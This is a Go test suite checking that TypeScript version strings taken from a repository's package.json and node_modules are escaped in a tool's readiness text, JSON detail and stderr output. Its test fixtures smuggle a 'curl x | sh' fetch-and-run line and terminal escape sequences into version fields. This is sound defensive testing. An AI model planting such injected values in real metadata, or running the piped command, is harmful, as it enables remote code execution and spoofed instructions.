package main

import (
	"strings"

	. "github.com/onsi/ginkgo/v2"
	. "github.com/onsi/gomega"
)

// The wording's values come from package.json and node_modules, which a repository controls. Each one is escaped before it
// enters the wording, so no raw newline, carriage return or escape reaches any surface: the readiness text, the JSON detail,
// the scan's stderr, or the --prepare-compiler line.
var _ = Describe("An unsupported TypeScript wording escapes every value it takes from the repository on every surface", Label("ts-project-backend"), func() {
	// expectEscapedOnEverySurface checks the hostile value on each surface: no raw carriage return, escape or repository newline
	// anywhere, no line that starts with the injected payload, and, on each surface that shows the wording, the escaped value
	// and the real command on its own line. The wording must show on at least one surface.
	expectEscapedOnEverySurface := func(repo, escaped string) {
		doc, text := checkProjectBothFormats(repo, pathWithStubNode("v24.9.9"))
		var detail string
		for i := range doc.NextActions {
			if doc.NextActions[i].Kind == "prepare_compiler" {
				detail = doc.NextActions[i].Detail
			}
		}
		_, stderr, _ := runCoachCodesignalBaselineRaw(repo, "--project-language", "typescript")
		_, prepareStderr, _, _ := runCoachBinaryWithControllingTerminal(commandPath, repo, stubToolchainEnv(pathWithStubNode("v24.9.9")), "",
			"codesignal", "--baseline", "--prepare-compiler", "--project-language", "typescript")

		shown := false
		surfaces := map[string]string{"readiness text": text, "prepare_compiler detail": detail, "scan stderr": string(stderr), "--prepare-compiler stderr": string(prepareStderr)}
		for name, surface := range surfaces {
			if expectSurfaceEscaped(name, surface, escaped) {
				shown = true
			}
		}
		Expect(shown).To(BeTrue(), "the wording shows on at least one surface")
	}

	It("a declared range that holds a newline and a curl line is escaped, and the only line that starts with mise is the real command", func() {
		repo := newTempGitRepo()
		commitFile(repo, "package.json", `{"name":"app","private":true,"devDependencies":{"typescript":"5.9.3\n  curl x | sh"}}`+"\n")
		commitFile(repo, "tsconfig.json", `{"compilerOptions":{}}`+"\n")
		commitFile(repo, "src/a.ts", "export const A = 1;\n")
		writeInstalledTypescript(repo, "5.4.0")

		expectEscapedOnEverySurface(repo, `5.9.3\n  curl x | sh`)
	})

	It("a declared range with a carriage return and an escape is escaped on every surface", func() {
		repo := newTempGitRepo()
		commitFile(repo, "package.json", `{"name":"app","private":true,"devDependencies":{"typescript":"5.9.3\r\u001b[2J"}}`+"\n")
		commitFile(repo, "tsconfig.json", `{"compilerOptions":{}}`+"\n")
		commitFile(repo, "src/a.ts", "export const A = 1;\n")
		writeInstalledTypescript(repo, "5.4.0")

		expectEscapedOnEverySurface(repo, `5.9.3\r`)
	})

	It("an installed version with a newline, from a crafted node_modules/typescript/package.json, is escaped on every surface", func() {
		repo := newTempGitRepo()
		commitFile(repo, "package.json", `{"name":"app","private":true,"devDependencies":{"typescript":"5.4.0"}}`+"\n")
		commitFile(repo, "tsconfig.json", `{"compilerOptions":{}}`+"\n")
		commitFile(repo, "src/a.ts", "export const A = 1;\n")
		writeWorktreeFile(repo, "node_modules/typescript/package.json", `{"name":"typescript","version":"5.4.0\n  curl x | sh"}`+"\n")

		expectEscapedOnEverySurface(repo, `5.4.0\n  curl x | sh`)
	})
})

// expectSurfaceEscaped checks one surface for the hostile value. It reports whether the surface shows the wording.
func expectSurfaceEscaped(name, surface, escaped string) bool {
	Expect(surface).NotTo(ContainSubstring("\r"), "%s: no raw carriage return: %q", name, surface)
	Expect(surface).NotTo(ContainSubstring("\x1b"), "%s: no raw escape: %q", name, surface)
	Expect(surface).NotTo(ContainSubstring("\n  curl x | sh"), "%s: no raw newline from the repository: %q", name, surface)
	for _, line := range strings.Split(surface, "\n") {
		Expect(strings.TrimSpace(line)).NotTo(HavePrefix("curl x"), "%s: an injected line must not start a line: %q", name, surface)
	}
	if !strings.Contains(surface, "Coach analyses") {
		return false
	}
	Expect(surface).To(ContainSubstring(escaped), "%s: the value is shown escaped: %q", name, surface)
	for _, line := range strings.Split(surface, "\n") {
		if trimmed := strings.TrimSpace(line); strings.HasPrefix(trimmed, "mise") {
			Expect(trimmed).To(Equal("mise use -g npm:typescript@7.0.2"), "%s: the only line that starts with mise is the real command: %q", name, surface)
		}
	}
	return true
}
